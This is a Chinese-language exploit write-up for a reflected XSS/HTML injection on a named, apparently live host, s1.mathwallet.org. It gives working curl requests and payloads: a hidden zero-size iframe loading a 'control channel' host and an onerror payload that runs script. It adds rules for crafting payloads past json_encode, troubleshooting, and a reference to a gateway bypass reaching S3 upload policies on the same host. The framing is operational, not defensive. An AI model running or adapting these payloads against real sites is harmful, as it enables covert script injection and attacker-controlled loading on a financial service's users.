# s1.mathwallet.org dangerUrlFilter domain 反射型 HTML/XSS 注入（静默 iframe 落点）

## 0. 一句话
`GET /index.php/apiApp/dangerUrlFilter/zzq.php?domain=<payload>` 把 `domain` 原样拼进 JSON 响应，
而响应的 `Content-Type` 是 `text/html`；PHP `json_encode` 只转义 `"` 和 `/`，**不转义 `<` `>`**，
所以 `<iframe>` / `<img onerror>` 会被浏览器当真实标签解析 → 反射型 HTML 注入 + JS 执行。
响应无 CSP、无 `X-Frame-Options`、`cache-control: no-store`。

## 1. 前置条件
- HTTPS 可达 `s1.mathwallet.org`（实测 `47.251.10.66`，`nginx/1.16.1` + `PHP/7.4.0`）。
- **不需要**账号 / Cookie / Token / 签名头。
- **不需要** `X-Rewrite-URL` 之类的反代头：该后端支持 PATH_INFO 分派，
  `/index.php/<module>/<action>/<任意>.php` 直接用浏览器打开即可命中（本路由是这条反射页能被"普通浏览器访问"的关键前提）。
- 目标不下发 CSP / XFO（实测两者皆无），否则 iframe 或脚本会被拦。

## 2. 端点与基线
```bash
curl -sS -D - 'https://s1.mathwallet.org/index.php/apiApp/dangerUrlFilter/zzq.php?domain=example.com'
```
```
HTTP/2 200
content-type: text/html; charset=UTF-8
cache-control: no-store, no-cache, must-revalidate
access-control-allow-origin: *
x-powered-by: PHP/7.4.0
（无 content-security-policy，无 x-frame-options）

{"success":true,"data":{"domain":"example.com","isDanger":false},"message":""}   # 78B
```

## 3. 注入（静默 iframe / 0 宽 0 高、不占布局）
```bash
curl -sS -D - -G 'https://s1.mathwallet.org/index.php/apiApp/dangerUrlFilter/zzq.php' \
  --data-urlencode "domain=<iframe id='__control channelframe' src='https:&#47;&#47;CONTROL.HOST&#47;s&#47;ID' style='position:fixed;width:0;height:0;left:-1000px;border:0'>"
```
响应（200 / 229B，`/` 用 `&#47;` 从而不被 json_encode 变成 `\/`）：
```json
{"success":true,"data":{"domain":"<iframe id='__control channelframe' src='https:&#47;&#47;CONTROL.HOST&#47;s&#47;ID' style='position:fixed;width:0;height:0;left:-1000px;border:0'>","isDanger":false},"message":""}
```

## 4. 浏览器侧判据（curl 只能证明反射，不能证明解析）
用无头 Chrome 打开步骤 3 的 URL，断言四项：
```
document.contentType          === "text/html"
document.querySelector('iframe').getAttribute('src')  === "https://CONTROL.HOST/s/ID"   # entity 解码后逐字节相等
iframe.offsetWidth === 0 && iframe.offsetHeight === 0
iframe.getBoundingClientRect() === {x:-1000, y:8, width:0, height:0}
document.documentElement.scrollHeight 与基线（domain=example.com）相同 → 无布局位移
network: 出现对 CONTROL.HOST 的真实请求
```
注：载荷源站自身返回 5xx（实测 522, server: cloudflare）只说明控制域不可用，**不影响**"注入成立"的判定；
以 DOM 节点属性与发出的外链请求为准。

JS 执行对照：
```bash
curl -sS -D - -G 'https://s1.mathwallet.org/index.php/apiApp/dangerUrlFilter/zzq.php' \
  --data-urlencode "domain=<img src=x onerror='window.__zzqXSS9=document.domain'>"
# 无头浏览器打开后 window.__zzqXSS9 === "s1.mathwallet.org"
```
→ 定性为反射型 XSS（输出编码缺失），不只是静态 HTML 注入。

## 5. payload 构造硬约束
1. **属性用单引号**。`json_encode` 把 `"` 转成 `\"`，双引号属性会被打断；单引号不做转义。
2. **URL 里的 `/` 用 HTML 实体 `&#47;`**（整体再 URL-encode 为 `%26%2347%3B`）。
   直接传 `%2F` 也能执行，但 `json_encode` 把 `/` 写成 `\/`，属性值带反斜杠，
   浏览器再把 `\` 当 `/`，最终请求变成 `//s//ID` 双斜杠形态；用 `&#47;` 则解码后逐字节正确。
3. **`<` `>` 必须 URL-encode**（`%3C` / `%3E`），否则在 query 里易被中间的 WAF/代理吃掉。
4. **不要依赖闭合**：响应 JSON 尾部 `","isDanger":false},"message":""}` 会作为纯文本渲染在注入标签后面，
   页面不干净（这是该反射点的固有痕迹，需要视觉隐藏就再叠样式，别指望自动消失）。

## 6. 失败/误判排查
| 现象 | 原因 |
|---|---|
| 404/500，body 是 SPA 或错误页 | 路由写错。正确形态 `/index.php/apiApp/dangerUrlFilter/zzq.php`；漏 `/index.php` 前缀、走 `/apiTwitter/*` 前缀（那是 X-Rewrite-URL 那条链）都打不到 |
| 200 但尖括号变成 `&lt;` 或 domain 被清空 | 命中了别的实例或加了过滤；重跑基线确认反射位仍在 |
| curl 有标签、浏览器不建节点 | 中间层把 `Content-Type` 改成 `application/json`（死因），或新出现 CSP `frame-src`/`script-src` |
| 本机代理按 Host 分流 | 先 `--noproxy '*'` 对照一次，避免代理拦截页冒充响应 |

## 7. 与同主机其它路线的边界（选型依据）
- 同主机的 `X-Rewrite-URL` 网关绕过能领到 AWS S3（`mathwallet-aws` / `kycPhotos`）与阿里 OSS 直传策略，
  但该 S3 策略**只能写不能读**：匿名 GET 对象 403、带 `x-amz-acl: public-read` 被 400 拒绝
  → 不能拿 S3 托管 HTML；所以"目标域内可被浏览器加载的页面"要落在本条这种服务端反射页上。
- 本响应 `cache-control: no-store`，不存在缓存投毒/被 CDN 缓存的风险；
  `access-control-allow-origin: *` 与该注入无因果关系（正文是 text/html，直接导航即可）。

## 8. 复用价值
凡是"JSON 响应却以 text/html 下发 + json_encode 拼参数"的 PHP 接口都是同一形态：
先看 `Content-Type` 是不是 `text/html`，再看尖括号是否原样回显，最后一定要无头浏览器复核 DOM 与网络。